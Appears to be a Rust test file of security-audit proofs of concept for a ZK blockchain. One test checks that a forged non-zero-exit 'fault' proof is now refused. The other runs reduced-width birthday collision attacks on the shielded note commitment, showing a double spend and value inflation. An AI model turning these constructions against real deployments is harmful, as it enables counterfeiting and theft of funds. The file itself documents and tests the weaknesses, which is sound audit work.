// ZK audit proofs of concept (2026-12-22), chain side. Each test passes on the
// audited tree because the weakness is present; the fix directive inverts it.

use bud_isa::{Instruction, Opcode};
use bud_proof::ExecutionPublicInputs;
use budlum_core::core::account::AccountState;
use budlum_core::core::address::Address;
use budlum_core::cross_domain::message::{CrossDomainMessage, CrossDomainMessageParams};
use budlum_core::cross_domain::MessageKind;
use budlum_core::domain::plugin::default_domain;
use budlum_core::domain::types::ConsensusKind;
use budlum_core::prover::{zk_program_hash, ZkProofSubmission};
use budlum_core::settlement::domains::submit_zk_proof;

fn inst(opcode: Opcode, rd: u8, rs1: u8, rs2: u8, imm: i32) -> u64 {
    Instruction {
        opcode,
        rd,
        rs1,
        rs2,
        imm,
    }
    .encode()
}

fn writes_digest(writes: &[(u64, u64)]) -> [u8; 32] {
    let mut acc = [0u64; 4];
    for &(slot, val) in writes {
        let mut st = [0u64; bud_vm::POSEIDON_WIDTH];
        st[0] = slot;
        st[1] = val;
        st[2..6].copy_from_slice(&acc);
        let out = bud_vm::poseidon_full_state(st);
        acc.copy_from_slice(&out[..4]);
    }
    let mut d = [0u8; 32];
    for (chunk, limb) in d.chunks_exact_mut(8).zip(acc) {
        chunk.copy_from_slice(&limb.to_le_bytes());
    }
    d
}

/// POC-8, inverted. `submit_zk_proof` used to ignore `exit_code`: a ZK domain
/// whose allowlisted program never fails was advanced by a "fault" proof that
/// stops after the first storage write, and the domain committed the partial
/// root. A proof that reports a non-zero exit code is now refused before the
/// fee is charged, and the domain does not move.
#[test]
fn settlement_refuses_a_fault_proof_as_a_state_transition() {
    let program = vec![
        inst(Opcode::Load, 1, 0, 0, 7),
        inst(Opcode::SWrite, 0, 1, 0, 0),
        inst(Opcode::Load, 2, 0, 0, 9),
        inst(Opcode::SWrite, 0, 2, 0, 1),
        inst(Opcode::Halt, 0, 0, 0, 0),
    ];
    let mut vm = bud_vm::Vm::new(8192);
    let honest = vm.run_receipt(&program);
    assert!(honest.success, "the allowlisted program never fails");
    let honest_root = writes_digest(&[(0, 7), (1, 9)]);
    assert_eq!(honest.state_writes_digest, honest_root);

    let mut trace: Vec<bud_vm::Step> = vm.trace[..2].to_vec();
    let mut fault = trace[1].clone();
    fault.pc = 2;
    fault.next_pc = 2;
    fault.instruction = Instruction {
        opcode: Opcode::Halt,
        rd: 0,
        rs1: 0,
        rs2: 0,
        imm: 0,
    };
    fault.src1_idx = 0;
    fault.src2_idx = 0;
    fault.dst_idx = 0;
    fault.src1_val = 0;
    fault.src2_val = 0;
    fault.dst_val = 0;
    fault.memory_addr = None;
    fault.memory_val = None;
    fault.is_memory_write = false;
    trace.push(fault);
    let partial_root = writes_digest(&[(0, 7)]);
    let chain_id = 45_262u64;
    let pi = ExecutionPublicInputs {
        chain_id,
        program_hash: bud_proof::canonical_set::program_hash_of(&program),
        initial_state_root: [0u8; 32],
        final_state_root: partial_root,
        sender: 0,
        nonce: 0,
        block_height: 0,
        memory_words: vm.memory_words(),
        gas_limit: vm.gas_limit,
        gas_used: 1,
        exit_code: 1,
        trace_len: trace.len() as u64,
        event_digest: [0u8; 32],
        state_writes_digest: partial_root,
    };
    // The fault proof is refused on its public inputs, before any proof byte
    // is read, so the refusal does not depend on whether such a proof can be
    // produced. The bytes below are never verified.
    let proof = bud_proof::ProofEnvelope {
        proof_format_version: bud_proof::adapter::PROOF_FORMAT_VERSION,
        backend: "plonky3".to_string(),
        p3_version: String::new(),
        fri_params_id: String::new(),
        public_inputs_hash: pi.hash(),
        proof_bytes: vec![0u8; 64],
        degree_bits: 4,
    };

    let domain_id = 901u32;
    let mut state = AccountState::new();
    state.current_block_height = 10;
    let mut dom = default_domain(domain_id, ConsensusKind::Zk, 90_100, "budzero-stark-v1", 1);
    dom.zk_program_allowlist = vec![zk_program_hash(&program)];
    state.settlement.domains.register(dom).expect("register");
    let submitter = Address::from([0x91; 32]);
    let fee = state.registry.params().proof_submission_fee;
    state.add_balance(&submitter, fee.saturating_mul(4));

    let h = 1u64;
    let payload_hash = ZkProofSubmission::payload_binding_hash(&proof, &pi, &program, domain_id, h);
    let sub = ZkProofSubmission {
        message: CrossDomainMessage::new(CrossDomainMessageParams {
            source_domain: domain_id,
            target_domain: domain_id,
            source_height: h,
            event_index: 0,
            nonce: h,
            sender: submitter,
            recipient: Address::zero(),
            payload_hash,
            kind: MessageKind::Custom(b"zk-proof".to_vec()),
            expiry_height: 1_000,
        }),
        proof,
        public_inputs: pi,
        program,
    };
    let balance_before = state.get_balance(&submitter);
    let burned_before = state.burned_total;
    let err = submit_zk_proof(&mut state, &sub, chain_id, 10, 0)
        .expect_err("a fault proof is not a state transition");
    assert!(err.contains("exit code 1"), "{err}");
    assert_eq!(
        state.get_balance(&submitter),
        balance_before,
        "refused before the fee"
    );
    assert_eq!(state.burned_total, burned_before);
    let d = state.settlement.domains.get(domain_id).expect("domain");
    assert_eq!(d.last_committed_height, 0, "the domain did not move");
    assert_ne!(d.last_committed_hash, partial_root);
    assert_ne!(d.last_committed_hash, honest_root);
}

/// The 2->1 structure of `private_transfer_v1::wide_compress4`, with the
/// compression function as a parameter. Lines map one to one.
fn wc4(f: &dyn Fn(u64, u64) -> u64, tag: u64, l: [u64; 4], r: [u64; 4]) -> [u64; 4] {
    let t0 = f(f(l[0], r[0]), tag);
    let t1 = f(f(l[1], r[1]), t0);
    let t2 = f(f(l[2], r[2]), t1);
    let t3 = f(f(l[3], r[3]), t2);
    let o0 = f(t0, t3);
    let o1 = f(t1, o0);
    let o2 = f(t2, o1);
    let o3 = f(t3, o2);
    [o0, o1, o2, o3]
}

const DOMAIN_OWNER_PK: u64 = 0x4244_4C4D_5056_3031;
const DOMAIN_NOTE_COMMIT_A: u64 = 0x4244_4C4D_5056_3032;
const DOMAIN_NOTE_COMMIT_B: u64 = 0x4244_4C4D_5056_3033;
const DOMAIN_NOTE_COMMIT_FINAL: u64 = 0x4244_4C4D_5056_3034;
const DOMAIN_NULLIFIER_A: u64 = 0x4244_4C4D_5056_3035;
const DOMAIN_NULLIFIER_B: u64 = 0x4244_4C4D_5056_3036;

fn commit_with(
    f: &dyn Fn(u64, u64) -> u64,
    value: u64,
    pk: [u64; 4],
    rho: [u64; 4],
    rcm: [u64; 4],
) -> [u64; 4] {
    let a = wc4(f, DOMAIN_NOTE_COMMIT_A, [value, 0, 0, 0], pk);
    let b = wc4(f, DOMAIN_NOTE_COMMIT_B, rho, rcm);
    wc4(f, DOMAIN_NOTE_COMMIT_FINAL, a, b)
}

fn nullifier_with(f: &dyn Fn(u64, u64) -> u64, sk: [u64; 4], rho: [u64; 4], pos: u64) -> [u64; 4] {
    let inner = wc4(f, DOMAIN_NULLIFIER_A, sk, rho);
    wc4(f, DOMAIN_NULLIFIER_B, inner, [pos, 0, 0, 0])
}

/// POC-9. The "256-bit wide-pipe" shielded note commitment carries 64 bits
/// per limb pair: one collision of the 64-bit Poseidon compression is a full
/// collision of the 256-bit commitment.
///
/// Part 1 shows the mirror is the production function (real Poseidon).
/// Part 2 runs both attacks at a 36-bit output width, where a birthday search
/// takes about 2^18 evaluations per side. At the real 64-bit width the same
/// search is about 2^32 per side.
///   - double spend: one note commitment, two (rho, rcm) openings, two
///     different nullifiers for the same note;
///   - inflation: one commitment that opens to a small and to a huge value.
#[test]
fn poc9_note_commitment_collapses_to_one_64_bit_collision() {
    use budlum_core::privacy::private_transfer_v1::{
        compute_note_commitment, derive_note_nullifier, derive_owner_pk, ShieldedNoteV1,
    };
    use budlum_note_packing::Digest4;
    let real = |a: u64, b: u64| bud_vm::poseidon4_hash(a, b);

    // ---- part 1: faithfulness ----
    let sk = Digest4::try_new([11, 22, 33, 44]).unwrap();
    let pk = derive_owner_pk(&sk);
    assert_eq!(
        pk.limbs(),
        wc4(
            &real,
            DOMAIN_OWNER_PK,
            sk.limbs(),
            [DOMAIN_OWNER_PK, 1, 2, 3]
        )
    );
    let rho = Digest4::try_new([5, 6, 7, 8]).unwrap();
    let rcm = Digest4::try_new([9, 10, 11, 12]).unwrap();
    let note = ShieldedNoteV1 {
        value: 1_000,
        owner_pk: pk,
        rho,
        rcm,
    };
    let c = compute_note_commitment(&note).unwrap();
    let c_limbs = Digest4::from_bytes_checked(&c.digest).unwrap().limbs();
    assert_eq!(
        c_limbs,
        commit_with(&real, 1_000, pk.limbs(), rho.limbs(), rcm.limbs())
    );
    assert_eq!(
        derive_note_nullifier(&sk, &rho, 3).unwrap().limbs(),
        nullifier_with(&real, sk.limbs(), rho.limbs(), 3)
    );

    // ---- part 2: the same code at a 36-bit compression output ----
    const T: u32 = 36;
    let mask = (1u64 << T) - 1;
    let toy = move |a: u64, b: u64| bud_vm::poseidon4_hash(a, b) & mask;
    let half = 1u64 << (T / 2);

    // double spend: rho1 is fixed by the transfer that creates the note
    let rho1 = rho.limbs();
    let mut table = std::collections::HashMap::with_capacity(half as usize);
    for x in 0..half {
        table.insert(toy(rho1[3], x), x);
    }
    let mut hit = None;
    for y in 1..(64 * half) {
        if y == rho1[3] {
            continue;
        }
        if let Some(&x) = table.get(&toy(y, 777)) {
            hit = Some((x, y));
            break;
        }
    }
    let (x, y) = hit.expect("a 36-bit birthday collision");
    let rcm1 = [9, 10, 11, x];
    let rho2 = [rho1[0], rho1[1], rho1[2], y];
    let rcm2 = [9, 10, 11, 777];
    let c1 = commit_with(&toy, 1_000, pk.limbs(), rho1, rcm1);
    let c2 = commit_with(&toy, 1_000, pk.limbs(), rho2, rcm2);
    assert_eq!(c1, c2, "one commitment, two openings");
    let n1 = nullifier_with(&toy, sk.limbs(), rho1, 3);
    let n2 = nullifier_with(&toy, sk.limbs(), rho2, 3);
    assert_ne!(n1, n2, "two nullifiers for the same note: a double spend");

    // inflation: small value v and value v' > 2^58 under the same owner key
    let pk0 = pk.limbs()[0];
    let mut small = std::collections::HashMap::with_capacity(half as usize);
    for v in 1..half {
        small.insert(toy(v, pk0), v);
    }
    let mut pair = None;
    for i in 0..(64 * half) {
        let big = (1u64 << 58) + i;
        if let Some(&v) = small.get(&toy(big, pk0)) {
            pair = Some((v, big));
            break;
        }
    }
    let (v, big) = pair.expect("a 36-bit collision between a small and a large value");
    assert!(v < half && big > (1u64 << 58));
    assert_eq!(
        commit_with(&toy, v, pk.limbs(), rho1, rcm1),
        commit_with(&toy, big, pk.limbs(), rho1, rcm1),
        "a note of {v} opens as a note of {big}"
    );
}
